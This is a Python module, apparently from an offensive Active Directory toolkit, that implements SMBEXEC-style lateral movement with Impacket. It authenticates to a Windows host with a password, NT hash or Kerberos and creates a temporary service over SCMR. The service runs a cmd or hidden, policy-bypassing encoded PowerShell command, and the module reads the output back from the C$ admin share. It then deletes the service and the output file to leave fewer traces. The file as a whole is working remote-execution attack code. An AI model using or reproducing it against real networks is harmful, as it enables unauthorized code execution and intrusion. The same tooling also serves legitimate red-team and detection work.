"""SMBEXEC-style command execution (lateral.smbexec, DESIGN.md §9 P2 "lateral
movement v1"). Creates a Windows service over SCMR (DCE/RPC svcctl — the
same primitive `net rpc service`/Impacket's smbexec.py use) whose binary
path is a one-shot cmd.exe/powershell.exe command redirected into a file on
an administrative share, starts it, reads the file back over SMB, then
deletes both the service and the output file. Mirrors smbexec.py's SHARE
mode only (always writes into the target's own admin share, default C$ —
never opens a local SMB server the way smbexec.py's -mode SERVER does, since
that needs root to bind :445 locally and there's no scenario here where the
target can't reach back to an admin share it already owns).
"""
from __future__ import annotations

import random
import string
import time
from base64 import b64encode
from dataclasses import dataclass
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from impacket.dcerpc.v5 import scmr, transport
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    transport = None
    scmr = None


class SmbexecError(Exception):
    pass


@dataclass
class ExecResult:
    output: str
    service_name: str


class SmbexecClient:
    def __init__(self, target: str, auth: AuthContext, *, share: str = "C$", service_name: Optional[str] = None) -> None:
        if transport is None:
            raise SmbexecError("the 'impacket' package is required for exec support — pip install impacket")
        self.target = target
        self.auth = auth
        self.share = share
        self.service_name = service_name or "".join(random.choice(string.ascii_letters) for _ in range(8))
        self._dce = None
        self._smb = None
        self._sc_handle = None

    def connect(self) -> "SmbexecClient":
        host = self.auth.dc_ip or self.target
        rpctransport = transport.DCERPCTransportFactory(rf"ncacn_np:{host}[\pipe\svcctl]")
        rpctransport.setRemoteHost(host)
        if hasattr(rpctransport, "set_credentials"):
            rpctransport.set_credentials(
                self.auth.username, self.auth.password or "", self.auth.domain,
                self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "",
            )
        rpctransport.set_kerberos(self.auth.use_kerberos, self.auth.dc_ip)

        self._dce = rpctransport.get_dce_rpc()
        try:
            self._dce.connect()
            self._dce.bind(scmr.MSRPC_UUID_SCMR)
        except Exception as exc:
            raise SmbexecError(f"SCMR bind failed: {exc}") from exc

        self._smb = rpctransport.get_smb_connection()
        self._smb.setTimeout(100000)

        resp = scmr.hROpenSCManagerW(self._dce)
        self._sc_handle = resp["lpScHandle"]
        return self

    def exec(self, command: str, shell_type: str = "cmd") -> ExecResult:
        if self._dce is None:
            raise SmbexecError("not connected — call connect() first")

        if shell_type == "powershell":
            data = '$ProgressPreference="SilentlyContinue";' + command
            data = "powershell.exe -NoP -NoL -sta -NonI -W Hidden -Exec Bypass -Enc " + b64encode(
                data.encode("utf-16le")
            ).decode()
        else:
            data = command

        output_name = "__" + str(time.time())[:9].replace(".", "")
        batch_file = "%SYSTEMROOT%\\" + "".join(random.choice(string.ascii_letters) for _ in range(8)) + ".bat"
        full_command = (
            f"%COMSPEC% /Q /c echo {data} ^> \\\\127.0.0.1\\{self.share}\\{output_name} 2^>^&1 > {batch_file} "
            f"& %COMSPEC% /Q /c {batch_file} & del {batch_file}"
        )

        try:
            resp = scmr.hRCreateServiceW(
                self._dce, self._sc_handle, self.service_name, self.service_name,
                lpBinaryPathName=full_command, dwStartType=scmr.SERVICE_DEMAND_START,
            )
            service = resp["lpServiceHandle"]
            try:
                scmr.hRStartServiceW(self._dce, service)
            except Exception:
                pass  # the service "fails to start" by design — it ran and exited already
            scmr.hRDeleteService(self._dce, service)
            scmr.hRCloseServiceHandle(self._dce, service)
        except Exception as exc:
            raise SmbexecError(f"service-based execution failed: {exc}") from exc

        output = self._read_output(output_name)
        return ExecResult(output=output, service_name=self.service_name)

    def _read_output(self, output_name: str) -> str:
        chunks: list[bytes] = []
        tries = 10
        while tries > 0:
            try:
                self._smb.getFile(self.share, output_name, chunks.append)
                break
            except Exception as exc:
                if "SHARING" in str(exc).upper():
                    time.sleep(1)
                    tries -= 1
                    continue
                raise SmbexecError(f"could not read command output: {exc}") from exc
        else:
            raise SmbexecError("timed out waiting for command output")
        try:
            self._smb.deleteFile(self.share, output_name)
        except Exception:
            pass
        return b"".join(chunks).decode(errors="replace")

    def close(self) -> None:
        if self._sc_handle is not None and self._dce is not None:
            try:
                scmr.hRCloseServiceHandle(self._dce, self._sc_handle)
            except Exception:
                pass
        if self._dce is not None:
            try:
                self._dce.disconnect()
            except Exception:
                pass
